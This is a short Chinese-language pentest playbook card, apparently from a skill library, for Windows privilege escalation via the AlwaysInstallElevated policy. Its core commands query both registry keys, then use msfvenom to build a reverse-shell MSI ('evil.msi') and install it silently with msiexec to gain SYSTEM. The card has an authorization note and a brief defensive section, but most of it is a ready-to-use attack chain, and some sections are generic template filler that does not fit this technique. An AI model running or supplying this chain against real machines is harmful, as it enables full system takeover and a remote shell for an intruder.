---
title: "AlwaysInstallElevated 提权"
severity: high
product: ""
versions: ""
ports: ""
keywords: "alwaysinstallelevated,提权,next-gen,ad,md,提权｜内网ad攻击·本地提权阶段｜alwaysinstallelevated,本地提权阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/alwaysinstallelevated.md"
---

# AlwaysInstallElevated 提权

> 域：内网AD攻击 · 阶段：本地提权 · 难度：入门
> 定位：AlwaysInstallElevated 提权（本地提权阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「AlwaysInstallElevated 提权」。双注册表位开启即 MSI 全权安装： SYSTEM 直通。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp -f msi > evil.msi && msiexec /quiet /qn /i evil.msi
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：alwaysinstallelevated
- 用 skill_search 检索：内网
- 用 skill_search 检索：本地提权
